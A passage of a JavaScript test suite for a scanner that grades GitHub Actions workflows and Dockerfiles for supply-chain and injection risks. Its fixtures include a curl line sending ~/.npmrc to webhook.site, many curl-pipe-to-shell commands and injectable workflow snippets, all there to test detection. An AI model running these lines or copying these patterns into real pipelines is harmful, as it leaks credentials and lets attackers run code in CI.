    assert.deepEqual(ids(scanWorkflow('workflow', job('pull_request_target', 'github.event.pull_request.merge_commit_sha')).findings), ['pwn-request/critical@7'], 'its merge commit')
    assert.deepEqual([ids(scanWorkflow('workflow', job('workflow_run', 'github.event.workflow_run.pull_requests[0].head.sha')).findings), ids(scanWorkflow('workflow', job('workflow_run', 'github.event.workflow_run.head_commit.id')).findings)],
      [['pwn-request/critical@7'], ['pwn-request/critical@7']], 'its run\'s pull request\'s, its head commit\'s')
    assert.deepEqual(ids(scanWorkflow('workflow', job('pull_request_target', "github.event['pull_request']['head']['sha']")).findings), ['pwn-request/critical@7'], 'by index syntax')
    assert.deepEqual(ids(scanWorkflow('workflow', job('pull_request_target', 'github.repository')).findings), [], 'its own')
    const comment = 'on: issue_comment\njobs:\n  a:\n    steps:\n      - run: gh pr checkout ${{ github.event.issue.number }}\n'
    assert.deepEqual(ids(scanWorkflow('workflow', comment).findings), ['pwn-request/critical@5'], 'on a comment, by the GitHub CLI')
  })

  it('an input an action of its own writes into a script, from an expression anyone can write', () => {
    const workflow = `on: pull_request_target\njobs:\n  a:\n    steps:\n      - uses: ./.github/actions/greet\n        with:\n          title: \${{ github.event.pull_request.title }}\n          body: \${{ github.event.pull_request.body }}\n          branch: \${{ github.head_ref }}\n`
    const action = 'runs:\n  using: composite\n  steps:\n    - run: echo "${{ inputs.title }} ${{ inputs[\'branch\'] }}"\n      shell: bash\n    - run: echo "$BODY"\n      env:\n        BODY: ${{ inputs.body }}\n      shell: bash\n'
    const scan = actions => ids(scanWorkflow('workflow', workflow, { actions }).findings)
    assert.deepEqual([scan(new Map([['.github/actions/greet', action]])), scan(null)], [['script-injection/critical@7', 'script-injection/critical@9'], []], 'by either syntax, not one it sets in env')
    const outer = 'runs:\n  using: composite\n  steps:\n    - uses: ./inner\n      with:\n        text: ${{ inputs.title }}\n    - uses: ./.github/actions/greet\n'
    assert.deepEqual(scan(new Map([['.github/actions/greet', outer], ['inner', 'runs:\n  using: composite\n  steps:\n    - run: echo "${{ inputs.text }}"\n      shell: bash\n']])),
      ['script-injection/critical@7'], 'one it hands to such an input of another of its own, however they use each other')
    const written = expression => scan(new Map([['.github/actions/greet', `runs:\n  using: composite\n  steps:\n    - run: echo "\${{ ${expression} }}"\n      shell: bash\n`]]))
    assert.deepEqual([written('inputs.prefix || inputs.title'), written('format(\'{0} {1}\', inputs.title, inputs[\'branch\'])')], [['script-injection/critical@7'], ['script-injection/critical@7', 'script-injection/critical@9']],
      'each an expression names, past braces in its strings')
  })

  it('its own actions each read once, however many use one', () => {
    const runs = script => `    - run: ${script}\n      shell: bash\n`, uses = (path, title) => `    - uses: ./${path}\n      with:\n        title: \${{ ${title} }}\n`
    const composite = steps => `runs:\n  using: composite\n  steps:\n${steps}`
    // Each uses the next twice, so the ways to the last double at each.
    const actions = new Map([...Array.from({ length: 20 }, (_, at) => [`a${at}`, composite(uses(`a${at + 1}`, 'inputs.title').repeat(2))]),
      ['a20', composite(runs('npm ci').repeat(500) + runs('echo "${{ inputs.title }}"'))]])
    const workflow = `on: pull_request_target\njobs:\n  a:\n    steps:\n${uses('a0', 'github.head_ref')}${'    - uses: ./a20\n'.repeat(500)}    - run: npx eslint .\n`
    const started = performance.now()
    assert.deepEqual(ids(scanWorkflow('workflow', workflow, { actions, lockfiles: [{ path: 'package-lock.json', names: new Set(['eslint']) }] }).findings), ['script-injection/critical@7'])
    assert.ok(performance.now() - started < 2000)
  })

  it('an image a job runs in named by an expression anyone can write', () => {
    const workflow = 'on: pull_request_target\njobs:\n  a:\n    container:\n      image: ghcr.io/org/app:${{ github.head_ref }}\n    steps:\n      - run: make\n'
    assert.deepEqual(ids(scanWorkflow('workflow', workflow).findings), ['script-injection/critical@5'])
  })

  it('a workflow_run\'s artifacts taken by the GitHub CLI', () => {
    const found = on => ids(scanWorkflow('workflow', `on: ${on}\njobs:\n  a:\n    steps:\n      - run: gh run download \${{ github.event.workflow_run.id }}\n`).findings)
    assert.deepEqual([found('workflow_run'), found('push')], [['untrusted-artifact/high@5'], []])
  })

  it('an action that installs a project\'s packages, by its name, not another tool\'s', () => {
    const lockfiles = [{ path: 'package-lock.json', names: new Set(['eslint']) }]
    const found = uses => ids(scanWorkflow('workflow', `on: push\njobs:\n  a:\n    steps:\n      - uses: ${uses}\n      - run: npx eslint .\n`, { lockfiles }).findings)
      .filter(id => id.startsWith('fetched-package'))
    assert.deepEqual([found('bahmutov/npm-install@v1'), found('cypress-io/github-action@v6')], [[], []])
    assert.deepEqual([found('cachix/install-nix-action@v27'), found('actions/setup-node@v4')], [['fetched-package/high@6'], ['fetched-package/high@6']])
  })

  it('other tools by how they are pinned', () => {
    assert.deepEqual(graded('pip install --upgrade pip setuptools\npip install flask==3.0.0\npip install flask'), ['fetched-package/notice@11', 'fetched-package/notice@11', 'fetched-package/moderate@12', 'fetched-package/high@13'])
    assert.deepEqual(graded('go install x.dev/y@v1.2.3\ngo install x.dev/y@latest\ngo install x.dev/a@v1.0.0 x.dev/b@latest\ngo run x.dev/c@v1.0.0 d@latest\ngo run -exec w x.dev/e@latest'), ['fetched-package/high@12', 'fetched-package/high@13', 'fetched-package/high@15'],
      'a Go version held to its checksum database, each package installed, not the arguments of one run')
    assert.deepEqual(graded('cargo install --locked x@1.0.0\ncargo install x@1.0.0\ncargo install --locked x@1.0.0 y\ncargo install --locked --git https://x/y --rev deadbee z'),
      ['fetched-package/moderate@12', 'fetched-package/high@13', 'fetched-package/high@14'], 'each crate, a repository by its whole commit alone')
    assert.deepEqual(graded('npm install\nyarn\nbun install'), ['unlocked-install/moderate@11', 'unlocked-install/low@12', 'unlocked-install/low@13'])
    assert.deepEqual(graded('docker run alpine\ndocker run node:20\ndocker pull node@sha256:' + 'c'.repeat(64) + '\ndocker run --pull always node@sha256:' + 'c'.repeat(64)), ['unpinned-image/high@11', 'unpinned-image/moderate@12'])
  })

  it('a fork\'s repository\'s description, which its owner writes, and a script saved by curl\'s -o joined to its file', () => {
    assert.deepEqual(graded('echo "${{ github.event.pull_request.head.repo.description }}"\necho "${{ github.event.workflow_run.head_repository.homepage }}"'),
      ['script-injection/high@11', 'script-injection/high@12'])
    assert.deepEqual(graded('curl -fsSLo/tmp/setup https://x/s.sh && sh /tmp/setup\nwget -qO- https://x/a.txt\nwget https://x/install.sh && sh install.sh\niwr https://x/s -OutFile setup.ps1; pwsh ./setup.ps1\ncurl -o env.sh https://x/e && . ./env.sh\ncurl https://x/s.sh>s.sh 2>&1 && sh s.sh\niwr https://x/w -OutFile w.ps1; & .\\w.ps1'),
      ['remote-script/high@11', 'remote-script/high@13', 'remote-script/high@14', 'remote-script/high@15', 'remote-script/high@16', 'remote-script/high@17'])
    assert.deepEqual(graded('echo "${{ github.event.workflow_run.head_repository.default_branch }}"'), ['script-injection/high@11'])
    assert.deepEqual(graded('echo "${{ github[\'event\'][ \'pull_request\' ].title }}"'), ['script-injection/high@11'], 'by index syntax')
    assert.deepEqual(graded('curl -fsSL https://x/i.sh |\n  sh\n# a |\nnpx left-pad'), ['remote-script/high@11', 'fetched-package/high@14'], 'a pipe the next line goes on from, not a comment\'s')
    const call = `on: pull_request_target\njobs:\n  a:\n    uses: org/wf/.github/workflows/x.yml@${SHA('a')}\n    with:\n      title: \${{ github.event.pull_request.title }}\n      ref: \${{ github.sha }}\n`
    assert.deepEqual(ids(scanWorkflow('workflow', call).findings), ['script-injection/critical@6'], 'one handed to a reusable workflow, which writes its inputs into its scripts')
    const own = 'on: pull_request_target\njobs:\n  a:\n    uses: ./.github/workflows/build.yml\n    with:\n      title: ${{ github.event.pull_request.title }}\n      branch: ${{ github.head_ref }}\n'
    const build = 'on: workflow_call\njobs:\n  b:\n    uses: ./.github/workflows/echo.yml\n    with:\n      text: ${{ inputs.title }}\n  c:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "$BRANCH"\n        env:\n          BRANCH: ${{ inputs.branch }}\n'
    const workflows = new Map([['.github/workflows/build.yml', build], ['.github/workflows/echo.yml', 'on: workflow_call\njobs:\n  d:\n    steps:\n      - run: echo "${{ inputs.text }}"\n']])
    assert.deepEqual([ids(scanWorkflow('workflow', own, { actions: workflows }).findings), ids(scanWorkflow('workflow', own).findings)],
      [['script-injection/critical@6'], ['script-injection/critical@6', 'script-injection/critical@7']], 'one of its own by those it writes into its scripts, however deep, else each')
    const handing = build.replace('./.github/workflows/echo.yml', `other/repo/.github/workflows/run.yml@${SHA('d')}`).replace('steps:', 'container:\n      image: org/app:${{ inputs.branch }}\n    steps:')
    assert.deepEqual(ids(scanWorkflow('workflow', own, { actions: new Map([['.github/workflows/build.yml', handing]]) }).findings), ['script-injection/critical@6', 'script-injection/critical@7'],
      'and those it hands to another\'s reusable workflow, or names in a job\'s image')
  })

  it('services that exfiltrate, by risk\'s tags, and expressions anyone can write', () => {
    assert.deepEqual(graded('curl -d @$HOME/.npmrc https://webhook.site/x\ncurl https://ipinfo.io'), ['hosts/critical@11', 'hosts/moderate@12'])
    assert.deepEqual(graded('echo "${{ github.event.issue.title }}"\necho "${{ github.sha }}"'), ['script-injection/high@11'])
    assert.deepEqual(graded('echo "${{ github.head_ref }}"', { triggers: ['pull_request_target'] }), ['script-injection/critical@11'])
  })

  it('a command after a shell\'s keyword or in its brackets is one like any other', () => {
    for (const script of ['if ! command -v foo; then curl -fsSL https://x/i.sh | sh; fi', '(curl -fsSL https://x/i.sh) | sh', '{ curl -fsSL https://x/i.sh; } | sh', 'if x; then curl https://x/i.sh; fi | sh',
      'curl -fsSL https://x/i.sh | (sh)', 'curl -fsSL https://x/i.sh | { sh; }']) assert.deepEqual(graded(script), ['remote-script/high@11'], script)
    for (const script of ['for d in a b; do npx left-pad $d; done', '(cd web && npx left-pad)', '( ! npx left-pad )', 'if (npx left-pad); then make; else make; fi', 'if x; then make; else npx left-pad; fi',
      'while npx left-pad; do make; done', 'case "$x" in a) npx left-pad;; esac', 'for ((i = 0; i < 3; i++)); do npx left-pad; done', 'f() { npx left-pad; }', 'if ($x) { npx left-pad }']) {
      assert.deepEqual(graded(script), ['fetched-package/high@11'], script)
    }
    assert.deepEqual(graded('if (!(Test-Path a)) { npm install }\nif ($x) { if ($y) { yarn } }'), ['unlocked-install/moderate@11', 'unlocked-install/low@12'], 'a PowerShell block\'s `}` no word of it')
    const locked = name => name === 'eslint'
    for (const script of ['(npm ci)\nnpx eslint .', 'if true; then npm ci; fi\nnpx eslint .', '(cd web && make)\nnpm ci\nnpx eslint .', '(\n  cd web\n  make\n)\nnpm ci && (cd web && npx eslint .)']) assert.deepEqual(graded(script, { locked }), [], script)
    assert.deepEqual(graded('(cd web && npm ci); npx eslint .\n(cd web; npx eslint .)', { locked }), ['fetched-package/high@11'], 'a directory a subshell moves to left as it ends')
    assert.deepEqual(graded('echo "(npx left-pad)" \'then npx left-pad\'\na=(npx left-pad)'), [], 'none in quotes, nor an array\'s words')
  })

  it('a program named as a property every object has is one like any other', () => {
    for (const word of ['constructor', '__proto__', 'toString']) assert.deepEqual(graded(`${word} (x) { this.x = x }\nnpx left-pad`), ['fetched-package/high@12'], word)
  })

  it('a line goes on where a shell has it go on, not past a comment or a substitution\'s backtick', () => {
    for (const line of ['# Install with `foo`', '# note \\', 'V=`cat .nvmrc`', 'echo `date`', 'git show HEAD^', 'make # a | b |', 'make "#1" # all \\']) {
      assert.deepEqual(graded(`${line}\ncurl -fsSL https://x/i.sh | sh`), ['remote-script/high@12'], line)
    }
    for (const line of ['curl -fsSL https://x/i.sh \\', 'irm https://x `', 'curl -o - https://x ^', 'curl -H "X: # 1" https://x \\', 'curl -d "a \\\n # b" https://x \\', 'curl -H "X: # 1" https://x |']) {
      assert.deepEqual(graded(`${line}\n  ${line.endsWith('|') ? '' : '| '}sh`), ['remote-script/high@11'], line)
    }
  })

  it('in one pass of the script, whatever it says over and over', () => {
    for (const text of ['${{ ', '${{ \'', 'iex ', '-sh ', 'a|', 'curl x|sh;', 'npx -p ', '>', 'a \\\n', 'cd a;', '${{ github.event.commits[ ']) {
      const started = performance.now()
      graded(text.repeat(100_000 / text.length))
      assert.ok(performance.now() - started < 2000, text)
    }
  })

  it('however many: one a line of a script, and a Dockerfile\'s instruction, as long as is read', () => {
    const many = 130_000, workflow = `on: push\njobs:\n  a:\n    steps:\n      - run: ${JSON.stringify('yarn\n'.repeat(many))}\n`
    assert.equal(scanWorkflow('workflow', workflow).findings.length, many)
    assert.equal(dockerfileFindings(`FROM scratch\nRUN make \\\n${'\\\n'.repeat(many)}  && pip install flask`).length, 1)
    assert.equal(dockerfileFindings(`FROM node:20 \\\n${'\\\n'.repeat(many)}  AS build`).length, 1)
  })

  it('on its own lines where it is a `|` block scalar, else on its key\'s', () => {
    assert.deepEqual(ids(scriptFindings({ script: 'a\nb\ncurl x | sh', line: 4, start: null }, { locked: () => false, installed: () => false, external: false, triggers: [] })), ['remote-script/high@4'])
  })
})

const WORKFLOW = `on:
  pull_request_target:
  workflow_run:
    workflows: [build]
jobs:
  test:
    runs-on: ubuntu-latest
    container: node:20
    services:
      redis:
        image: redis@sha256:${'d'.repeat(64)}
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: myorg/shared-action@main
      - uses: third/party@v1
      - uses: third/pinned@${SHA('a')} # v1.0.0
      - uses: third/short@abc1234
      - uses: docker://alpine:3.20
      - uses: ./.github/actions/setup
      - run: |
          npx eslint .
          npx left-pad
        working-directory: web
      - uses: actions/github-script@v7
        with:
          script: |
            core.info("\${{ github.event.comment.body }}")
      - uses: actions/download-artifact@v4
        with:
          run-id: \${{ github.event.workflow_run.id }}
  reuse:
    uses: third/workflows/.github/workflows/deploy.yml@v1
    secrets: inherit
`

describe('a workflow\'s findings by its own text', () => {
  it('each uses:, image and step, graded, on its line', () => {
    const scan = scanWorkflow('workflow', WORKFLOW, { owner: 'myorg', lockfiles: [{ path: 'web/package-lock.json', names: new Set(['eslint']) }, { path: 'api/package-lock.json', names: new Set(['left-pad']) }] })
    assert.deepEqual(ids(scan.findings), [
      'unpinned-image/moderate@8', 'unpinned/moderate@13', 'pwn-request/critical@15', 'unpinned/moderate@16', 'unpinned/high@17', 'short-sha/high@19', 'unpinned-image/moderate@20',
      // eslint locked by web's lockfile and installed by the local action; left-pad only api's.
      'fetched-package/high@24', 'unpinned/moderate@26', 'script-injection/critical@28', 'unpinned/moderate@30', 'untrusted-artifact/high@30', 'unpinned/high@34', 'secrets-inherited/high@34',
    ])
    assert.deepEqual(scan.uses.map(({ kind, uses, line }) => [kind, uses, line]), [
      ['action', 'actions/checkout@v4', 13], ['action', 'myorg/shared-action@main', 16], ['action', 'third/party@v1', 17], ['action', `third/pinned@${SHA('a')}`, 18],
      ['action', 'third/short@abc1234', 19], ['local', './.github/actions/setup', 21], ['action', 'actions/github-script@v7', 26], ['action', 'actions/download-artifact@v4', 30],
      ['workflow', 'third/workflows/.github/workflows/deploy.yml@v1', 34],
    ])
    assert.equal(scan.uses[3].comment, 'v1.0.0')
  })

  it('a `./` action where a checkout before it put another repository: that repository\'s at its ref, pinned or not; the repository\'s own from where it is', () => {
    const checkout = (inputs, path = './my-action') => `on: push\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@${SHA('c')} # v4.3.1\n        with:\n${
      Object.entries(inputs).map(([key, value]) => `          ${key}: ${value}\n`).join('')}      - run: echo hi\n      - uses: '${path}'\n`
    const scan = (inputs, path, owner = 'org') => {
      const { uses, findings } = scanWorkflow('workflow', checkout(inputs, path), { owner })
      return [uses.slice(1).map(({ kind, key, path: at, line }) => key ? `${kind} ${key}@${line}` : `${kind} ${at}@${line}`), ids(findings)]
    }
    const theirs = { repository: 'org/my-action', ref: 'master', token: '${{ steps.app-token.outputs.token }}', path: "'my-action'" }
    // Its ref looked for as checkout does, a branch before a tag.
    assert.deepEqual(scan(theirs), [['action org/my-action@master # checkout@12'], ['unpinned/moderate@12']])
    assert.deepEqual(scan(theirs, './my-action', 'me'), [['action org/my-action@master # checkout@12'], ['unpinned/high@12']], 'another owner\'s')
    assert.deepEqual(scan(theirs, './my-action/sub/'), [['action org/my-action/sub@master # checkout@12'], ['unpinned/moderate@12']], 'an action in a directory of it')
    assert.deepEqual(scan({ ...theirs, ref: `${SHA('d')} # v1.2.0` }), [[`action org/my-action@${SHA('d')} # v1.2.0@12`], []], 'at a commit, with its ref\'s comment')
    assert.deepEqual(scan({ ...theirs, ref: SHA('D') })[0], [`action org/my-action@${SHA('d')}@12`], 'a commit in either case, as checkout reads one')
    assert.deepEqual([scan({ ...theirs, ref: 'refs/tags/v1' }), scan({ ...theirs, ref: 'REFS/HEADS/v1' })[0]],
      [[['action org/my-action@refs/tags/v1@12'], ['unpinned/moderate@12']], ['action org/my-action@refs/heads/v1@12']], 'a tag or a branch alone')
    assert.deepEqual(scan({ repository: 'org/my-action' }, './sub'), [['action org/my-action/sub@HEAD@9'], ['unpinned/moderate@9']], 'at the workspace, of its default branch')
    assert.deepEqual(scan({ path: 'src' }, './src/.github/actions/setup'), [['local .github/actions/setup@9'], []], 'the repository\'s own, checked out to a path')
    assert.deepEqual(scan({ repository: '${{ github.repository }}', path: 'my-action' }, './my-action'), [['local @10'], []])
    for (const inputs of [{ repository: '${{ inputs.repo }}', path: 'my-action' }, { ...theirs, ref: '${{ inputs.ref }}' }, { ...theirs, path: '${{ runner.temp }}/x' }, { ...theirs, path: '../x' }]) {
      assert.deepEqual(scan(inputs)[0], [`local my-action@${inputs.token ? 12 : 10}`], `as written: ${JSON.stringify(inputs)}`)
    }
    assert.deepEqual(scan(theirs, './other')[0], ['local other@12'], 'elsewhere than it is')
    assert.deepEqual(scan(theirs, '$/my-action')[0], ['local my-action@12'], 'the repository\'s own at the commit running, whatever is checked out')
    const after = 'on: push\njobs:\n  a:\n    steps:\n      - uses: ./my-action\n      - uses: actions/checkout@v4\n        with:\n          repository: org/my-action\n          path: my-action\n'
    assert.equal(scanWorkflow('workflow', after).uses[0].kind, 'local', 'a checkout after it')
    const again = after.replace('      - uses: ./my-action\n', '') + '      - uses: actions/checkout@v4\n        with:\n          path: my-action\n      - uses: ./my-action\n'
    assert.equal(scanWorkflow('workflow', again).uses.at(-1).kind, 'local', 'the latest checkout at its path')
    assert.deepEqual(ownFilesOf('workflow', checkout(theirs)).actions, [], 'none of its own read for it')
  })

  it('a checkout that may not run: none that never does, and one with a condition only for a step of the same', () => {
    const steps = (...lines) => `on: push\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@v4\n${lines.join('')}`
    const theirs = when => `      - uses: actions/checkout@v4\n${when ? `        if: ${when}\n` : ''}        with:\n          repository: org/my-action\n          ref: v1\n          path: my-action\n`
    const step = when => `      - uses: ./my-action\n${when ? `        if: ${when}\n` : ''}`
    const ran = text => scanWorkflow('workflow', text).uses.at(-1).key ?? 'own'
    assert.deepEqual([theirs('false'), theirs('${{ false }}')].map(each => ran(steps(each, step()))), ['own', 'own'], 'one that never runs')
    assert.deepEqual([theirs('true'), theirs('${{ true }}')].map(each => ran(steps(each, step()))), ['org/my-action@v1 # checkout', 'org/my-action@v1 # checkout'])
    const push = "github.event_name == 'push'"
    assert.equal(ran(steps(theirs(push), step())), 'own', 'the repository\'s own, checked out whether or not it does')
    assert.equal(ran(steps(theirs(push), step(`\${{ ${push} }}`))), 'org/my-action@v1 # checkout', 'a step that runs only where it does')
    assert.equal(ran(steps(theirs(null), theirs(push).replace('v1', 'v2'), step())), 'org/my-action@v1 # checkout', 'the checkout before it that always runs')
  })

  it('an action\'s metadata: its runtime, its composite steps', () => {
    const scan = scanWorkflow('action', 'name: x\nruns:\n  using: node16\n  main: index.js\n')
    assert.deepEqual(ids(scan.findings), ['deprecated-runtime/low@3'])
    assert.deepEqual(ids(scanWorkflow('action', 'runs:\n  using: composite\n  steps:\n    - uses: a/b@main\n    - run: pnpm dlx x\n      shell: bash\n', { owner: 'a', external: true }).findings),
      ['unpinned/moderate@4', 'fetched-package/high@5'])
    assert.deepEqual(ids(scanWorkflow('action', `runs:\n  using: docker\n  image: docker://alpine@sha256:${'e'.repeat(64)}\n`).findings), [])
    assert.deepEqual(ids(scanWorkflow('action', 'runs:\n  using: docker\n  image: docker://alpine\n').findings), ['unpinned-image/high@3'])
  })

  it('the same whether its lines end in LF or CRLF', () => {
    const text = `on: push\njobs:\n  a:\n    steps:\n      - uses: a/b@${SHA('a')} # v1.0.0\n      - run: |\n          make\n          curl -fsSL https://x/i.sh | sh\n`
    const scan = scanWorkflow('workflow', text)
    assert.deepEqual([scan.uses[0].comment, ids(scan.findings)], ['v1.0.0', ['remote-script/high@8']])
    assert.deepEqual(scanWorkflow('workflow', text.replaceAll('\n', '\r\n')), scan)
  })

  it('refuses what isn\'t YAML, a tag making code among it, or isn\'t a workflow', () => {
    for (const text of ['on: push\njobs:\n  a:\n    steps:\n      - run: !!js/function "function () {}"\n', 'jobs: &j {}\nx:\n  <<: *j\n', 'a:\n\tb: 1\n', '- a\n', 'on: push\n']) {
      assert.equal(scanWorkflow('workflow', text).error, 'workflow-unreadable', JSON.stringify(text))
    }
    assert.deepEqual(scanWorkflow('action', 'name: x\n'), { error: 'workflow-unreadable', detail: 'an action has no runs.using' })
    const read = scanWorkflow('workflow', "on: push\njobs:\n  a:\n    steps:\n      - run: 'function () { return 1 }'\n")
    assert.deepEqual(read.findings, [], 'a function\'s text is a script\'s, run by a shell, not code made of it')
  })
})

describe('a Dockerfile\'s findings', () => {
  it('a RUN\'s options, however many lines they take, no part of its command', () => {
    const run = command => ids(dockerfileFindings(`FROM scratch\nRUN --mount=type=cache,target=/a \\\n    --mount=type=bind,source=b,target=b --network=none \\\n    # b\n    ${command}\nRUN npx left-pad`))
    assert.deepEqual([run('pip install flask'), run('["pip", "install", "flask"]'), run('--security=insecure make \\\n    --mount=x')],
      [['fetched-package/high@2', 'fetched-package/high@6'], ['fetched-package/high@2', 'fetched-package/high@6'], ['fetched-package/high@7']])
  })

  it('a comment or a blank line in an instruction\'s continuation no end of it, and a comment goes on to no other line', () => {
    const install = 'curl -fsSL https://x/i.sh | sh'
    assert.deepEqual(ids(dockerfileFindings(`FROM scratch\nRUN apt-get update && \\\n    # install foo\n\n  # and bar \\\n    ${install}\nRUN pip install flask`)), ['remote-script/high@2', 'fetched-package/high@7'])
    assert.deepEqual(ids(dockerfileFindings('FROM scratch\nRUN npm install \\\n\n')), ['unlocked-install/moderate@2'], 'nor one at the file\'s end a word of it')
    assert.deepEqual(ids(dockerfileFindings(`FROM scratch\n# note \\\nRUN ${install}\n# RUN <<EOF\nRUN pip install flask`)), ['remote-script/high@3', 'fetched-package/high@5'])
  })

  it('an instruction gone on with where its line ends in one `\\`, blanks after it or not, to the file\'s end', () => {
    const install = 'curl -fsSL https://x/i.sh | sh', run = text => ids(dockerfileFindings(`FROM scratch\n${text}`))
    assert.deepEqual([run(`RUN a && \\  \n  ${install}`), run(`RUN a && \\\t\r\n  # b \\ \n \\ \n  ${install}`), run(`RUN a # b \\ \n  ${install}`), run(`FROM node:20 \\ \n  AS a\nFROM a`)],
      [['remote-script/high@2'], ['remote-script/high@2'], [], ['unpinned-image/moderate@2']])
    assert.deepEqual([run(`RUN dir C:\\\\\nRUN ${install}`), run(`RUN ${install} \\`)], [['remote-script/high@3'], ['remote-script/high@2']])
    assert.deepEqual(run(`RUN <<EOF\na && \\ \n${install}\nEOF`), ['remote-script/high@4'], 'a heredoc\'s as its shell reads them')
  })

  it('a comment within a RUN\'s command through the last of its lines, as Docker joins them, a heredoc\'s its line alone', () => {
    const install = 'curl -fsSL https://x/i.sh | sh', run = text => ids(dockerfileFindings(`FROM scratch\n${text}\nRUN npx left-pad`))
    assert.deepEqual([run(`RUN a # b \\\n  ${install}`), run(`RUN --mount=type=ssh \\\n  a \\\n  && b # c \\\n  && ${install} \\\n  && d`)], [['fetched-package/high@4'], ['fetched-package/high@7']])
    assert.deepEqual([run(`RUN ${install} # b \\\n  && c`), run(`RUN echo "# b" x#y \\\n  && ${install}`), run(`RUN echo "a \\\n  b # c \\\n  d" && ${install}`)],
      [['remote-script/high@2', 'fetched-package/high@4'], ['remote-script/high@2', 'fetched-package/high@4'], ['remote-script/high@2', 'fetched-package/high@5']], 'a command before it run, and no comment in quotes or a word')
    assert.deepEqual(run(`RUN v="$(sed "s/ #.*//" f)" \\\n  && ${install}`), ['remote-script/high@2', 'fetched-package/high@4'], 'nor in the quotes a substitution in quotes has')
    assert.deepEqual(run(`RUN <<EOF\na # b \\\n${install}\nEOF`), ['remote-script/high@4', 'fetched-package/high@6'])
    assert.deepEqual(ids(dockerfileFindings(`FROM scratch\nRUN a # b \\\n  ${install} \\`)), [])
  })

  it('its images by a tag and what its RUN commands fetch, each on its line', () => {
    assert.deepEqual(ids(dockerfileFindings(`FROM node:20 AS build\nRUN npm ci && \\\n    curl -fsSL https://x/i.sh | sh\nFROM build\nFROM alpine@sha256:${'a'.repeat(64)}\nFROM python:\${PY}\nRUN ["pip", "install", "requests"]\nRUN ["sh", "-c", "pip install flask"]\nRUN --mount=type=cache,target=/root/.cache --network=default pip install requests\nFROM scratch`)),
      ['unpinned-image/moderate@1', 'remote-script/high@2', 'unpinned-image/moderate@6', 'fetched-package/high@7', 'fetched-package/high@8', 'fetched-package/high@9'])
    assert.deepEqual(ids(dockerfileFindings('FROM scratch\nRUN <<EOF\nset -e\ncurl -fsSL https://x/i.sh | sh\nEOF\nRUN echo done')), ['remote-script/high@4'], 'a heredoc\'s script')
    assert.deepEqual(ids(dockerfileFindings('FROM scratch\nRUN <<\'SCRIPT-END\'\necho hi\nSCRIPT-END\nFROM node:20')), ['unpinned-image/moderate@5'], 'one whose delimiter is more than a word\'s letters')
  })
})


// An action's repository: main at A, its history A > B > C; v1.0.0 at C,
// v1.1.0 and the v1 that moves with it at B, v2.0.0 at A, and v2 moved to D,
// a commit on no branch; `latest` at A.
const ACT = {
  info: { fullName: 'org/act', defaultBranch: 'main' },
  tags: [{ tag: 'v1.0.0', oid: SHA('c') }, { tag: 'v1.1.0', oid: SHA('b') }, { tag: 'v1', oid: SHA('b') }, { tag: 'v2.0.0', oid: SHA('a') }, { tag: 'v2', oid: SHA('d') }, { tag: 'latest', oid: SHA('a') }],
  branches: [{ branch: 'main', oid: SHA('a') }, { branch: 'dev', oid: SHA('9') }],
  history: { main: [SHA('a'), SHA('b'), SHA('c')], [SHA('a')]: [SHA('a'), SHA('b'), SHA('c')], [SHA('b')]: [SHA('b'), SHA('c')] },
  missing: [SHA('0')],
  files: {
    [`action.yml@${SHA('b')}`]: 'runs:\n  using: composite\n  steps:\n    - uses: other/thing@main\n    - uses: $/sub\n    - run: curl -sSL https://x/y.sh | bash\n      shell: bash\n',
    [`action.yml@${SHA('a')}`]: 'runs:\n  using: docker\n  image: Dockerfile\n',
    [`Dockerfile@${SHA('a')}`]: 'FROM alpine\n',
    [`action.yaml@${SHA('c')}`]: 'runs:\n  using: node20\n  main: index.js\n',
  },
}

describe('a reference resolved on GitHub', () => {
  const resolve = async (text, comment = null, repos = null, owner = 'me') => {
    const source = actionsSourceOf(repos ?? { 'org/act': ACT })
    const resolved = await resolveAction(readUses(text, { comment }), source, { owner })
    return { ...resolved, asked: source.asked, found: ids(resolved.findings) }
  }

  it('a moving tag where its line\'s release is, an older line than the latest, and its code', async () => {
    const v1 = await resolve('org/act@v1')
    assert.deepEqual([v1.at, v1.commit, v1.tags], ['tag', SHA('b'), ['v1.1.0', 'v1']])
    assert.deepEqual(v1.found, ['outdated/low', 'unpinned/high@4', 'remote-script/high@6'])
    assert.deepEqual(v1.findings.slice(1).map(({ file }) => file), ['action.yml', 'action.yml'])
    assert.deepEqual(v1.uses, ['other/thing@main', `org/act/sub@${SHA('b')}`], 'its own `$/` at the commit read')
  })

  it('a moving tag where no release of its line is, on no branch, as a repository taken has its tags', async () => {
    assert.deepEqual((await resolve('org/act@v2')).found, ['tag-off-release/high', 'tag-off-branch/low', 'action-missing/moderate'])
  })

  it('a branch, a tag and a branch of one name, neither, and a tag that is no version', async () => {
    assert.deepEqual((await resolve('org/act@main')).found, ['branch-ref/high', 'unpinned-image/high@1'])
    assert.deepEqual((await resolve('org/act@v1', null, { 'org/act': { ...ACT, branches: [...ACT.branches, { branch: 'v1', oid: SHA('e') }] } })).found.slice(0, 1), ['ambiguous-ref/high'])
    assert.deepEqual((await resolve('org/act@nope')).found, ['ref-missing/moderate'])
    // v1 both a tag, at B, and a branch, at A: a checkout's branch first, or either alone.
    const both = { 'org/act': { ...ACT, branches: [...ACT.branches, { branch: 'v1', oid: SHA('a') }] } }
    const resolved = async key => { const found = await resolveAction(usesOfKey(key), actionsSourceOf(both)); return [found.commit, found.at, ids(found.findings)] }
    assert.deepEqual(await resolved('org/act@v1 # checkout'), [SHA('a'), 'branch', ['ambiguous-ref/high', 'branch-ref/high', 'unpinned-image/high@1']])
    assert.deepEqual(await resolved('org/act@refs/heads/v1'), [SHA('a'), 'branch', ['branch-ref/high', 'unpinned-image/high@1']])
    assert.deepEqual(await resolved('org/act@refs/tags/v1'), [SHA('b'), 'tag', ['outdated/low', 'unpinned/high@4', 'remote-script/high@6']])
    assert.deepEqual([await resolved('org/act@refs/heads/v1.1.0'), await resolved('org/act@refs/tags/dev')].map(([, , found]) => found), [['ref-missing/moderate'], ['ref-missing/moderate']])
    assert.deepEqual((await resolved('org/act@nope # checkout'))[2], ['ref-missing/moderate'])
    const head = await resolve('org/act@HEAD', null, { 'org/act': { ...ACT, tags: [...ACT.tags, { tag: 'main', oid: SHA('e') }] } })
    assert.deepEqual([head.found, head.at, head.commit], [['branch-ref/high', 'unpinned-image/high@1'], 'branch', SHA('a')], 'HEAD, as a checkout with no ref, its default branch alone')
